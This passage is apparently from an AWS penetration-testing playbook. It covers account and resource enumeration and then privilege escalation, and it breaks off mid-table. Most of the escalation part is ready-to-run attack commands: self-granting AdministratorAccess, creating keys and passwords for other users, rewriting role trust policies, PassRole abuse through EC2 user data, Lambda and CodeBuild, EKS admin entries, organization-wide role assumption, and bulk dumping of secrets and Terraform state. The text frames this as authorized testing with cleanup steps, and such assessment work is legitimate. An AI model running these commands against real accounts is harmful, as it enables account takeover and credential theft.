`iam:GetAccountAuthorizationDetails` returns every user, group, role, and policy document in the account. Pull it once and work offline.

```bash
aws iam get-account-authorization-details > gaad.json

# Who can assume each role
jq -r '.RoleDetailList[] | [.RoleName, (.AssumeRolePolicyDocument.Statement | map(.Principal) | tostring)] | @tsv' gaad.json
# Users with their groups and attached policies
jq -r '.UserDetailList[] | [.UserName, (.GroupList | join(",")), ([.AttachedManagedPolicies[].PolicyName] | join(","))] | @tsv' gaad.json
# Managed policies in use whose default version allows "*" or "iam:*"
jq -r '.Policies[] | select(any(.PolicyVersionList[] | select(.IsDefaultVersion) | .Document.Statement | if type=="array" then .[] else . end | select(.Effect=="Allow") | (.Action // empty) | if type=="array" then .[] else . end; test("^(\\*|iam:\\*)$"))) | .PolicyName' gaad.json
```

_Sample output (role trusts):_

```text
AppServerRole                   [{"Service":"ec2.amazonaws.com"}]
LambdaAdminRole                 [{"Service":"lambda.amazonaws.com"}]
OrganizationAccountAccessRole   [{"AWS":"arn:aws:iam::111122223333:root"}]
vendor-monitoring               [{"AWS":"*"}]
```

```bash
cloudsplaining download --profile target && cloudsplaining scan --input-file target.json --output ./cloudsplaining/
iamactionhunter --collect --profile target && iamactionhunter --account 123456789012 --query 'iam:PassRole,iam:Create*,iam:Put*,iam:Attach*'
```

Other account-level IAM reads:

```bash
aws iam get-account-summary                      # counts: users, roles, MFA devices, root access keys present
aws iam get-account-password-policy
aws iam generate-credential-report && aws iam get-credential-report --query Content --output text | base64 -d > cred-report.csv
aws iam list-users --query 'Users[].[UserName,CreateDate,PasswordLastUsed]' --output table
aws iam list-virtual-mfa-devices --assignment-status Unassigned
aws iam list-open-id-connect-providers && aws iam list-saml-providers
aws iam list-instance-profiles --query 'InstanceProfiles[].[InstanceProfileName,Roles[0].RoleName]' --output table
```

> The credential report shows, per user: password enabled, MFA active, key age, and last-used service — the fastest way to pick users with console access and no MFA, or keys nobody has rotated in years.

### Organization and Identity Center

```bash
aws organizations describe-organization          # works from any member account
aws organizations list-accounts --query 'Accounts[].[Id,Name,Email,Status]' --output table
aws organizations list-roots
aws organizations list-delegated-administrators
aws organizations list-policies --filter SERVICE_CONTROL_POLICY
aws organizations list-policies --filter RESOURCE_CONTROL_POLICY
aws organizations describe-policy --policy-id p-examplepolicyid --query Policy.Content --output text | jq .
aws iam list-account-aliases
aws account list-regions --region-opt-status-contains ENABLED ENABLED_BY_DEFAULT --query 'Regions[].RegionName' --output text
```

_Sample output of `describe-organization`:_

```text
{
    "Organization": {
        "Id": "o-a1b2c3xxxx",
        "Arn": "arn:aws:organizations::111122223333:organization/o-a1b2c3xxxx",
        "FeatureSet": "ALL",
        "MasterAccountId": "111122223333",
        "MasterAccountEmail": "aws-root@target.com"
    }
}
```

> Every member account can read the management account's ID and root e-mail. Read the SCPs before planning: they explain why an "Allow" in IAM still fails, and which regions and services are fenced off.

```bash
aws sso-admin list-instances
aws sso-admin list-permission-sets --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx
aws sso-admin describe-permission-set --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx \
  --permission-set-arn arn:aws:sso:::permissionSet/ssoins-7223a1b2c3xxxxxx/ps-1a2b3c4d5exxxxxx
aws sso-admin list-managed-policies-in-permission-set --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx \
  --permission-set-arn arn:aws:sso:::permissionSet/ssoins-7223a1b2c3xxxxxx/ps-1a2b3c4d5exxxxxx
aws sso-admin get-inline-policy-for-permission-set --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx \
  --permission-set-arn arn:aws:sso:::permissionSet/ssoins-7223a1b2c3xxxxxx/ps-1a2b3c4d5exxxxxx
aws sso-admin list-account-assignments --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx --account-id 444455556666 \
  --permission-set-arn arn:aws:sso:::permissionSet/ssoins-7223a1b2c3xxxxxx/ps-1a2b3c4d5exxxxxx
aws identitystore list-users --identity-store-id d-9067xxxxxx --query 'Users[].[UserName,UserId]' --output table
aws identitystore list-groups --identity-store-id d-9067xxxxxx --query 'Groups[].[DisplayName,GroupId]' --output table
aws identitystore list-group-memberships --identity-store-id d-9067xxxxxx --group-id 90677a1b2c-1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx
```

### Fast resource sweep

Four ways to learn what exists without walking every service in every region:

```bash
# Resource Explorer: one search across services and regions (when an index exists)
aws resource-explorer-2 list-indexes
aws resource-explorer-2 search --query-string "*" --max-results 1000 --query 'Resources[].[ResourceType,Region,Arn]' --output text
aws resource-explorer-2 search --query-string "service:lambda region:eu-west-1"

# AWS Config: counts per resource type, then SQL over recorded configuration
aws configservice get-discovered-resource-counts --query 'resourceCounts[]' --output table
aws configservice select-resource-config --query 'Results[]' --output text --expression \
  "SELECT resourceId, awsRegion, configuration.instanceType, configuration.publicIpAddress WHERE resourceType = 'AWS::EC2::Instance'"

# Tagging API: ARNs of every tagged resource in the region
aws resourcegroupstaggingapi get-resources --query 'ResourceTagMappingList[].ResourceARN' --output text | tr '\t' '\n'

# Cost Explorer: which services (and, from the management account, which accounts) are really in use
aws ce get-cost-and-usage --time-period Start=2026-05-01,End=2026-06-01 --granularity MONTHLY --metrics UnblendedCost \
  --group-by Type=DIMENSION,Key=SERVICE --query 'ResultsByTime[0].Groups[].[Keys[0],Metrics.UnblendedCost.Amount]' --output text | sort -t$'\t' -k2 -nr | head -20
```

_Sample output of `get-discovered-resource-counts`:_

```text
----------------------------------------------
|        GetDiscoveredResourceCounts         |
+--------+-----------------------------------+
| count  |          resourceType             |
+--------+-----------------------------------+
|  212   |  AWS::IAM::Role                   |
|  96    |  AWS::Lambda::Function            |
|  41    |  AWS::S3::Bucket                  |
|  27    |  AWS::EC2::Instance               |
|  9     |  AWS::RDS::DBInstance             |
|  3     |  AWS::EKS::Cluster                |
+--------+-----------------------------------+
```

> Cost Explorer bills the client $0.01 per API request. With a Config aggregator, `select-aggregate-resource-config --configuration-aggregator-name <name>` runs the same SQL across the whole organization.

```bash
cloudfox aws --profile target inventory
cloudfox aws --profile target endpoints          # every public-facing hostname and URL, ready for scanning
```

### Compute

```bash
# All regions: instance, private IP, public IP, instance profile
for r in $(aws ec2 describe-regions --query 'Regions[].RegionName' --output text); do
  aws ec2 describe-instances --region "$r" --output text --query \
    'Reservations[].Instances[].[Placement.AvailabilityZone,InstanceId,PrivateIpAddress,PublicIpAddress,IamInstanceProfile.Arn]'
done

# User data: bootstrap scripts with passwords, tokens, domain-join secrets
aws ec2 describe-instance-attribute --instance-id i-0a1b2c3d4e5f6xxxx --attribute userData --query UserData.Value --output text | base64 -d
aws ec2 describe-launch-templates --query 'LaunchTemplates[].[LaunchTemplateId,LaunchTemplateName]' --output text
aws ec2 describe-launch-template-versions --launch-template-id lt-0a1b2c3d4e5f6xxxx --versions '$Latest' \
  --query 'LaunchTemplateVersions[].LaunchTemplateData.UserData' --output text | base64 -d

# Where is IMDSv1 still allowed (HttpTokens = optional)?
aws ec2 describe-instances --query 'Reservations[].Instances[?MetadataOptions.HttpTokens==`optional`].[InstanceId,MetadataOptions.HttpPutResponseHopLimit]' --output text

# Which instances can be reached through Systems Manager (targets for section 6)
aws ssm describe-instance-information --query 'InstanceInformationList[].[InstanceId,PingStatus,PlatformName,IPAddress,ResourceType]' --output table

# Windows administrator password (needs the launch key pair's private key)
aws ec2 get-password-data --instance-id i-0a1b2c3d4e5f6xxxx --priv-launch-key ./prod-key.pem
```

_Sample output of the user-data decode:_

```text
#!/bin/bash
yum install -y amazon-cloudwatch-agent
export DB_HOST=prod-db.c1a2b3xxxxxx.eu-west-1.rds.amazonaws.com
export DB_PASSWORD='S4mple-Db-Pass-Redacted!'
aws s3 cp s3://target-deploy-artifacts/app.tar.gz /opt/app/
```

**Network exposure:**

```bash
aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0 \
  --query 'SecurityGroups[].{ID:GroupId,Name:GroupName,Open:IpPermissions[?contains(IpRanges[].CidrIp,`0.0.0.0/0`)].[IpProtocol,FromPort,ToPort]}'
aws ec2 describe-network-interfaces --query 'NetworkInterfaces[?Association.PublicIp].[Association.PublicIp,PrivateIpAddress,Description]' --output table
aws elbv2 describe-load-balancers --query 'LoadBalancers[?Scheme==`internet-facing`].[LoadBalancerName,DNSName]' --output table
aws route53 list-hosted-zones --query 'HostedZones[].[Id,Name,Config.PrivateZone]' --output table
aws route53 list-resource-record-sets --hosted-zone-id Z0123456789EXAMPLE --query 'ResourceRecordSets[].[Name,Type,ResourceRecords[0].Value,AliasTarget.DNSName]' --output text
```

> Private hosted zones are a map of the internal network. Public records that point at deleted buckets, Elastic Beanstalk environments, or released Elastic IPs are takeover candidates.

### Lambda, API Gateway, and containers

```bash
# Functions with environment variables (API keys, DB passwords, tokens)
aws lambda list-functions --query 'Functions[?Environment.Variables].{Name:FunctionName,Role:Role,Env:Environment.Variables}'
# Download the deployed code
aws lambda get-function --function-name billing-export --query Code.Location --output text | xargs curl -so billing-export.zip
aws lambda get-policy --function-name billing-export --query Policy --output text | jq .      # who may invoke it
aws lambda list-function-url-configs --function-name billing-export                            # public URL? AuthType NONE?
aws lambda list-event-source-mappings --function-name billing-export

aws apigateway get-rest-apis --query 'items[].[id,name]' --output table
aws apigateway get-api-keys --include-values --query 'items[].[name,value]' --output table
aws apigatewayv2 get-apis --query 'Items[].[ApiId,Name,ApiEndpoint]' --output table
```

_Sample output of the environment-variable query:_

```text
[
    {
        "Name": "billing-export",
        "Role": "arn:aws:iam::123456789012:role/LambdaAdminRole",
        "Env": {
            "DB_PASSWORD": "S4mple-Db-Pass-Redacted!",
            "STRIPE_API_KEY": "sk_live_...REDACTED...",
            "EXPORT_BUCKET": "target-backups"
        }
    }
]
```

```bash
aws ecr describe-repositories --query 'repositories[].[repositoryName,repositoryUri]' --output table
aws ecr describe-images --repository-name app --query 'sort_by(imageDetails,&imagePushedAt)[-5:].[imageTags[0],imagePushedAt]' --output table
aws ecr get-repository-policy --repository-name app --query policyText --output text | jq .

aws ecs list-clusters
aws ecs list-task-definitions --query 'taskDefinitionArns' --output text
aws ecs describe-task-definition --task-definition app:42 \
  --query 'taskDefinition.{TaskRole:taskRoleArn,ExecRole:executionRoleArn,Containers:containerDefinitions[].{Name:name,Env:environment,Secrets:secrets}}'

aws eks list-clusters
aws eks describe-cluster --name prod --query 'cluster.{Endpoint:endpoint,Public:resourcesVpcConfig.endpointPublicAccess,CIDRs:resourcesVpcConfig.publicAccessCidrs,Auth:accessConfig.authenticationMode,Role:roleArn}'
aws eks list-access-entries --cluster-name prod
aws eks update-kubeconfig --name prod --region eu-west-1 && kubectl auth can-i --list
```

### Storage, databases, and messaging

```bash
aws s3api list-buckets --query 'Buckets[].Name' --output text
aws s3api get-bucket-policy --bucket target-backups --query Policy --output text | jq .
aws s3api get-public-access-block --bucket target-backups
aws s3api get-bucket-versioning --bucket target-backups
aws s3control get-public-access-block --account-id 123456789012

aws rds describe-db-instances --query 'DBInstances[].[DBInstanceIdentifier,Engine,Endpoint.Address,PubliclyAccessible,MasterUsername,IAMDatabaseAuthenticationEnabled,StorageEncrypted]' --output table
aws rds describe-db-snapshots --query 'DBSnapshots[].[DBSnapshotIdentifier,DBInstanceIdentifier,Encrypted,SnapshotCreateTime]' --output table
aws dynamodb list-tables
aws dynamodb describe-table --table-name Customers --query 'Table.[ItemCount,TableSizeBytes,KeySchema]'
aws redshift describe-clusters --query 'Clusters[].[ClusterIdentifier,Endpoint.Address,PubliclyAccessible,MasterUsername]' --output table
aws efs describe-file-systems --query 'FileSystems[].[FileSystemId,Name,Encrypted]' --output table

aws sqs list-queues
aws sns list-topics
aws kms list-keys --query 'Keys[].KeyId' --output text
aws kms get-key-policy --key-id 1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx --query Policy --output text | jq .
aws kms list-grants --key-id 1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx
```

### Where secrets live

```bash
aws secretsmanager list-secrets --query 'SecretList[].[Name,Description,LastAccessedDate]' --output table
aws ssm describe-parameters --query 'Parameters[].[Name,Type,LastModifiedDate]' --output table
aws cloudformation describe-stacks --query 'Stacks[].{Stack:StackName,Params:Parameters,Outputs:Outputs}'
aws cloudformation get-template --stack-name app-prod --query TemplateBody
aws codebuild list-projects --query projects --output text
aws codebuild batch-get-projects --names app-ci --query 'projects[].{Name:name,Role:serviceRole,Env:environment.environmentVariables,Privileged:environment.privilegedMode}'
aws amplify list-apps --query 'apps[].[name,environmentVariables]'
aws elasticbeanstalk describe-configuration-settings --application-name app --environment-name app-prod \
  --query 'ConfigurationSettings[].OptionSettings[?Namespace==`aws:elasticbeanstalk:application:environment`].[OptionName,Value]' --output text
aws glue get-connections --query 'ConnectionList[].[Name,ConnectionProperties.JDBC_CONNECTION_URL,ConnectionProperties.USERNAME,ConnectionProperties.PASSWORD]' --output text
aws appsync list-graphql-apis --query 'graphqlApis[].[apiId,name,authenticationType]' --output table
```

_Sample output of `secretsmanager list-secrets`:_

```text
-------------------------------------------------------------------------------
|                                 ListSecrets                                 |
+----------------------+--------------------------------+---------------------+
|  prod/db/master      |  RDS master credentials        |  2026-06-16T00:00Z  |
|  prod/stripe/api-key |  Payments API key              |  2026-06-17T00:00Z  |
|  ci/github-token     |  Deploy token for app repo     |  2026-05-02T00:00Z  |
+----------------------+--------------------------------+---------------------+
```

```bash
cloudfox aws --profile target env-vars           # Lambda, ECS, App Runner, SageMaker, Lightsail in one table
cloudfox aws --profile target secrets
pacu --session target --module-name ec2__download_userdata --exec
```

### AI / ML services

```bash
aws bedrock list-foundation-models --query 'modelSummaries[].modelId' --output text
aws bedrock get-model-invocation-logging-configuration        # empty = prompts and responses are not logged
aws bedrock list-guardrails
aws bedrock-agent list-agents
aws bedrock-agent list-knowledge-bases                        # then list-data-sources: S3 buckets, wikis, SharePoint
aws bedrock-agentcore-control list-agent-runtimes
aws bedrock-agentcore-control list-code-interpreters
aws iam list-service-specific-credentials --all-users --service-name bedrock.amazonaws.com   # long-term Bedrock API keys (ABSK...)
aws sagemaker list-notebook-instances --query 'NotebookInstances[].[NotebookInstanceName,NotebookInstanceStatus,Url]' --output table
aws sagemaker list-endpoints
```

> A compromised principal with `bedrock:InvokeModel*` is an "LLMjacking" finding even without data access: it lets an outsider run up the client's bill. Agents, AgentCore runtimes, and code interpreters each carry an execution role — treat them like Lambda functions when hunting for privilege escalation. Long-term Bedrock API keys sit on `BedrockAPIKey-*` IAM users that nobody reviews; anyone who can create an access key or login profile for one of those users inherits its Bedrock permissions.

### What is watching

Know the logging and detection coverage before choosing how loud to be, and report the gaps.

```bash
aws cloudtrail describe-trails --query 'trailList[].{Name:Name,MultiRegion:IsMultiRegionTrail,Org:IsOrganizationTrail,Bucket:S3BucketName}' --output table
aws cloudtrail get-event-selectors --trail-name org-trail      # are S3 / Lambda data events recorded?
aws guardduty list-detectors
aws guardduty get-detector --detector-id 12abc34d567e8fa901bc2d34e56789f0 --query '{Status:Status,Features:Features[].[Name,Status]}'
aws securityhub describe-hub
aws accessanalyzer list-analyzers --query 'analyzers[].[name,type,status]' --output table
aws configservice describe-configuration-recorder-status
aws ec2 get-snapshot-block-public-access-state
aws ec2 get-image-block-public-access-state
aws ec2 get-allowed-images-settings
aws ec2 get-instance-metadata-defaults
```

**Read the client's own findings** — the defenders' tools have already listed the exposed and vulnerable resources:

```bash
aws accessanalyzer list-findings --analyzer-arn arn:aws:access-analyzer:eu-west-1:123456789012:analyzer/account-analyzer \
  --filter '{"status":{"eq":["ACTIVE"]}}' --query 'findings[].[resourceType,resource,isPublic]' --output table
aws securityhub get-findings --max-items 50 --query 'Findings[].[Title,Resources[0].Id]' --output table \
  --filters '{"SeverityLabel":[{"Value":"CRITICAL","Comparison":"EQUALS"}],"RecordState":[{"Value":"ACTIVE","Comparison":"EQUALS"}]}'
aws inspector2 list-findings --max-items 50 --query 'findings[].[title,resources[0].id]' --output table \
  --filter-criteria '{"severity":[{"comparison":"EQUALS","value":"CRITICAL"}]}'
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=ConsoleLogin --max-items 20 \
  --query 'Events[].[EventTime,Username]' --output table       # who the real administrators are
```

---

<br>

## 5. Privilege Escalation

Review IAM permissions, passable roles, modifiable workloads, and stored credentials that let the current principal act as a more privileged one.

### Quick commands

```bash
# What can I pass, and to what?
aws iam list-roles --query 'Roles[].[RoleName,to_string(AssumeRolePolicyDocument.Statement[].Principal)]' --output text
aws iam list-instance-profiles --query 'InstanceProfiles[].[InstanceProfileName,Roles[0].RoleName]' --output table
aws iam list-entities-for-policy --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam list-policies --scope Local --only-attached --query 'Policies[].[PolicyName,Arn,DefaultVersionId]' --output table
```

```bash
pacu --session target --module-name iam__privesc_scan --exec
pmapper --profile target graph create && pmapper --profile target query 'preset privesc *'
cloudfox aws --profile target permissions
```

> IAM permissions only tell half the story: a permissions boundary, an SCP or RCP, or a session policy can still deny the call. When an escalation that "should" work fails, decode the error (section 3) before moving on.

### Escalation paths at a glance

[pathfinding.cloud](https://pathfinding.cloud) is the maintained catalogue with prerequisites for each path; these are the ones that come up most.

| You hold | Move | You become |
|---|---|---|
| `iam:CreatePolicyVersion` | New default version of a policy attached to you with `"Action":"*"` | Admin |
| `iam:SetDefaultPolicyVersion` | Switch to an older, broader version | Whatever that version grants |
| `iam:AttachUserPolicy` / `AttachGroupPolicy` / `AttachRolePolicy` | Attach `AdministratorAccess` | Admin |
| `iam:PutUserPolicy` / `PutGroupPolicy` / `PutRolePolicy` | Add an inline allow-all policy | Admin |
| `iam:AddUserToGroup` | Join a privileged group | The group's permissions |
| `iam:CreateAccessKey` | New key for another user (fails if they already have two) | That user |
| `iam:CreateLoginProfile` / `UpdateLoginProfile` | Set a console password for another user | That user (console) |
| `iam:UpdateAssumeRolePolicy` | Add yourself to a role's trust policy | That role |
| `sts:AssumeRole` on `*` | Assume any role whose trust policy allows your account | That role |
| `iam:PassRole` + `ec2:RunInstances` | Launch an instance with a privileged instance profile | The instance role |
| `iam:PassRole` + `lambda:CreateFunction` + `lambda:InvokeFunction` | New function with a privileged role | The function role |
| `lambda:UpdateFunctionCode` (or `UpdateFunctionConfiguration` to add a layer) | Change the code of an existing privileged function | The function role |
| `iam:PassRole` + `cloudformation:CreateStack` | Stack that creates IAM resources using a service role | The stack role |
| `codebuild:StartBuild` | Override the buildspec of an existing project (no `PassRole` needed) | The project's service role |
| `iam:PassRole` + `codebuild:CreateProject` | New project with a privileged role | The project role |
| `iam:PassRole` + `ecs:RegisterTaskDefinition` + `ecs:RunTask` | Run your container with a privileged task role | The task role |
| `iam:PassRole` + `glue:CreateJob` / `sagemaker:CreateNotebookInstance` / `bedrock-agentcore:CreateCodeInterpreter` | Same pattern on other compute | The passed role |
| `sagemaker:CreatePresignedNotebookInstanceUrl` | Open an existing notebook and use its terminal | The notebook role |
| `bedrock-agentcore:StartCodeInterpreterSession` + `InvokeCodeInterpreter` | Run code in an existing interpreter and read its execution role credentials | The interpreter role |
| `ssm:SendCommand` / `ssm:StartSession` | Run commands on an instance, then read IMDS | The instance role |
| `ec2-instance-connect:SendSSHPublicKey` | Push a 60-second SSH key to an instance | The instance role |
| `ec2:ModifyInstanceAttribute` + stop/start | Replace user data so it runs your script at boot | The instance role |
| `eks:CreateAccessEntry` + `eks:AssociateAccessPolicy` | Grant yourself `AmazonEKSClusterAdminPolicy` | Cluster admin |
| `secretsmanager:GetSecretValue` / `ssm:GetParameter*` | Read stored keys and passwords | Whoever they belong to |
| `kms:CreateGrant` / `kms:PutKeyPolicy` | Give yourself decrypt on a key | Reader of everything it protects |
| `sso-admin:CreateAccountAssignment` (management or delegated admin account) | Assign yourself an admin permission set in any account | Admin, organization-wide |
| `sts:AssumeRoot` (management or delegated admin account) | Short root session in a member account | Root (task-scoped) |

### Hunt for credentials already in the account

Stored secrets are the most common way up, and reading them changes nothing.

```bash
# Everything Parameter Store will decrypt for you
aws ssm get-parameters-by-path --path / --recursive --with-decryption --query 'Parameters[].[Name,Value]' --output text

# Every secret you can read
for s in $(aws secretsmanager list-secrets --query 'SecretList[].Name' --output text); do
  printf '%s = ' "$s"; aws secretsmanager get-secret-value --secret-id "$s" --query SecretString --output text 2>&1 | head -c 300; echo
done

# User data of every instance in the region
for i in $(aws ec2 describe-instances --query 'Reservations[].Instances[].InstanceId' --output text); do
  echo "== $i"; aws ec2 describe-instance-attribute --instance-id "$i" --attribute userData --query UserData.Value --output text | base64 -d 2>/dev/null
done

# Terraform state in S3: every resource attribute, including generated passwords and keys
aws s3 ls s3://target-terraform-state --recursive | grep -i tfstate
aws s3 cp s3://target-terraform-state/prod/terraform.tfstate - | jq -r '.. | objects | to_entries[] | select((.key | test("password|secret|token|private_key"; "i")) and .value != null) | "\(.key) = \(.value)"' | sort -u
```

_Sample output of `get-parameters-by-path`:_

```text
/prod/app/db_password          S4mple-Db-Pass-Redacted!
/prod/app/jwt_signing_key      c2FtcGxlLWp3dC1rZXktcmVkYWN0ZWQ...
/shared/ci/deploy_access_key   AKIAIOSFODNN7EXAMPLE
/shared/ci/deploy_secret_key   wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
```

### Policy manipulation (direct self-escalation)

```bash
cat > admin.json <<'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}
EOF
```

**⚠️ New default version of a policy already attached to you** (a policy keeps five versions; note the current default so you can switch back):

```bash
aws iam create-policy-version --policy-arn arn:aws:iam::123456789012:policy/dev-deploy --policy-document file://admin.json --set-as-default
```

_Sample output:_

```text
{
    "PolicyVersion": {
        "VersionId": "v4",
        "IsDefaultVersion": true,
        "CreateDate": "2026-06-17T09:20:41+00:00"
    }
}
```

```bash
# Restore
aws iam set-default-policy-version --policy-arn arn:aws:iam::123456789012:policy/dev-deploy --version-id v3
aws iam delete-policy-version --policy-arn arn:aws:iam::123456789012:policy/dev-deploy --version-id v4
```

**⚠️ Attach or inline a policy:**

```bash
aws iam attach-user-policy --user-name dev-anna --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam attach-role-policy --role-name AppServerRole --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam put-user-policy --user-name dev-anna --policy-name assess-2026-06 --policy-document file://admin.json
aws iam add-user-to-group --user-name dev-anna --group-name Administrators
```

### Becoming another principal

**⚠️ Access key for a more privileged user:**

```bash
aws iam list-access-keys --user-name admin-jdoe        # two keys already = the call fails; never delete a client key to make room
aws iam create-access-key --user-name admin-jdoe
```

_Sample output:_

```text
{
    "AccessKey": {
        "UserName": "admin-jdoe",
        "AccessKeyId": "AKIAIOSFODNN7EXAMPLE",
        "Status": "Active",
        "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "CreateDate": "2026-06-17T09:31:07+00:00"
    }
}
```

**⚠️ Console password** (`create` only works for users without one; `update` overwrites the real user's password and locks them out — agree it first):

```bash
aws iam create-login-profile --user-name svc-deploy --password 'Assess-2026!x' --no-password-reset-required
```

**⚠️ Add yourself to a role's trust policy** (the call replaces the whole document: back it up and append):

```bash
aws iam get-role --role-name LambdaAdminRole --query Role.AssumeRolePolicyDocument > trust-original.json
jq '.Statement += [{"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::123456789012:user/dev-anna"},"Action":"sts:AssumeRole"}]' \
  trust-original.json > trust-new.json
aws iam update-assume-role-policy --role-name LambdaAdminRole --policy-document file://trust-new.json
aws sts assume-role --role-arn arn:aws:iam::123456789012:role/LambdaAdminRole --role-session-name assess
# Restore
aws iam update-assume-role-policy --role-name LambdaAdminRole --policy-document file://trust-original.json
```

> IAM changes take a few seconds to propagate. Retry the `assume-role` before concluding it failed.

### `iam:PassRole` to a new resource

**⚠️ EC2** — no inbound access needed: the instance acts with the passed role from its own user data.

```bash
cat > userdata.sh <<'EOF'
#!/bin/bash
aws iam attach-user-policy --user-name dev-anna --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
EOF
aws ec2 run-instances --image-id ami-0a1b2c3d4e5f6xxxx --instance-type t3.micro --subnet-id subnet-0a1b2c3d4e5f6xxxx \
  --iam-instance-profile Name=AdminInstanceProfile --user-data file://userdata.sh \
  --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=assessment-2026-06}]'
# Cleanup
aws ec2 terminate-instances --instance-ids i-0a1b2c3d4e5f6xxxx
```

> Amazon Linux 2023 images ship with the AWS CLI. Use `--image-id resolve:ssm:/aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64` to get the current one without looking it up.

**⚠️ Lambda** — return the role's own credentials instead of changing anything with them:

```bash
cat > lambda_function.py <<'EOF'
import os
def lambda_handler(event, context):
    return {k: v for k, v in os.environ.items() if k in ("AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN")}
EOF
zip -q fn.zip lambda_function.py
aws lambda create-function --function-name assessment-probe --runtime python3.13 --handler lambda_function.lambda_handler \
  --role arn:aws:iam::123456789012:role/LambdaAdminRole --zip-file fileb://fn.zip
aws lambda invoke --function-name assessment-probe out.json && jq . out.json
# Cleanup
aws lambda delete-function --function-name assessment-probe
```

_Sample output:_

```text
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
{
  "AWS_ACCESS_KEY_ID": "ASIAIOSFODNN7EXAMPLE",
  "AWS_SECRET_ACCESS_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "AWS_SESSION_TOKEN": "IQoJb3JpZ2luX2VjE...TRUNCATED..."
}
```

**⚠️ CloudFormation** — the stack's service role does the privileged work:

```bash
aws cloudformation create-stack --stack-name assessment-probe --template-body file://template.yaml \
  --role-arn arn:aws:iam::123456789012:role/CloudFormationDeployRole --capabilities CAPABILITY_NAMED_IAM
aws cloudformation delete-stack --stack-name assessment-probe
```

### Modifying an existing workload

**⚠️ Lambda code** (back up first, restore afterwards):

```bash
aws lambda get-function --function-name billing-export --query Code.Location --output text | xargs curl -so billing-export-original.zip
aws lambda update-function-code --function-name billing-export --zip-file fileb://fn.zip
aws lambda invoke --function-name billing-export out.json
aws lambda update-function-code --function-name billing-export --zip-file fileb://billing-export-original.zip      # restore
```

**CodeBuild buildspec override** — runs your commands as the project's service role without touching the project:

```bash
cat > buildspec.yml <<'EOF'
version: 0.2
phases:
  build:
    commands:
      - aws sts get-caller-identity
      - aws iam attach-user-policy --user-name dev-anna --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
EOF
BUILD=$(aws codebuild start-build --project-name app-ci --buildspec-override file://buildspec.yml --query build.id --output text)
aws codebuild batch-get-builds --ids "$BUILD" --query 'builds[].[buildStatus,logs.groupName,logs.streamName]' --output text
```

> Build output is stored in CloudWatch Logs, where you usually cannot delete it — do not print credentials there. Also review each project's webhook filters: an `ACTOR_ACCOUNT_ID` or branch pattern without `^` and `$` anchors lets an outside contributor trigger privileged builds (the "CodeBreach" class of bug).

**SageMaker notebook** — a browser terminal running as the notebook's role:

```bash
aws sagemaker create-presigned-notebook-instance-url --notebook-instance-name ml-research --query AuthorizedUrl --output text
```

**⚠️ EC2 user data swap** (needs a stop/start — downtime, and instance-store data is lost):

```bash
aws ec2 stop-instances --instance-ids i-0a1b2c3d4e5f6xxxx
aws ec2 modify-instance-attribute --instance-id i-0a1b2c3d4e5f6xxxx --attribute userData --value file://userdata.b64
aws ec2 start-instances --instance-ids i-0a1b2c3d4e5f6xxxx
```

> User data normally runs only on first boot. To run on every boot, wrap the script in a multipart cloud-init document with `cloud_final_modules: [[scripts-user, always]]`, then base64-encode it into `userdata.b64`.

### EKS access entries

When the cluster's authentication mode includes `API`, IAM alone decides who is cluster admin.

```bash
aws eks describe-cluster --name prod --query cluster.accessConfig.authenticationMode --output text
aws eks create-access-entry --cluster-name prod --principal-arn arn:aws:iam::123456789012:user/dev-anna
aws eks associate-access-policy --cluster-name prod --principal-arn arn:aws:iam::123456789012:user/dev-anna \
  --policy-arn arn:aws:eks::aws:cluster-access-policy/AmazonEKSClusterAdminPolicy --access-scope type=cluster
aws eks update-kubeconfig --name prod && kubectl auth can-i '*' '*' --all-namespaces
# Cleanup
aws eks delete-access-entry --cluster-name prod --principal-arn arn:aws:iam::123456789012:user/dev-anna
```

_Sample output:_

```text
API_AND_CONFIG_MAP
...
Updated context arn:aws:eks:eu-west-1:123456789012:cluster/prod in /home/user/.kube/config
yes
```

### Organization-level escalation

From the management account (or a delegated administrator), one account becomes all accounts.

```bash
# Default cross-account admin role created with every member account
aws sts assume-role --role-arn arn:aws:iam::444455556666:role/OrganizationAccountAccessRole --role-session-name assess

# ⚠️ Identity Center: assign yourself an existing admin permission set in any account
aws sso-admin create-account-assignment --instance-arn arn:aws:sso:::instance/ssoins-7223a1b2c3xxxxxx \
  --permission-set-arn arn:aws:sso:::permissionSet/ssoins-7223a1b2c3xxxxxx/ps-1a2b3c4d5exxxxxx \
  --target-type AWS_ACCOUNT --target-id 444455556666 --principal-type USER --principal-id 90677a1b2c-9f8e7d6c-5b4a-4c3d-9e8f-7a6b5cxxxxxx

# Centralized root access: a 15-minute root session in a member account, limited to one task policy
aws iam list-organizations-features
aws sts assume-root --target-principal 444455556666 --task-policy-arn arn=arn:aws:iam::aws:policy/root-task/IAMAuditRootUserCredentials
```

_Sample output of `list-organizations-features`:_

```text
{
    "OrganizationId": "o-a1b2c3xxxx",
    "EnabledFeatures": [
        "RootCredentialsManagement",
        "RootSessions"
    ]
}
```

| Root task policy | What the session can do in the member account |
|---|---|
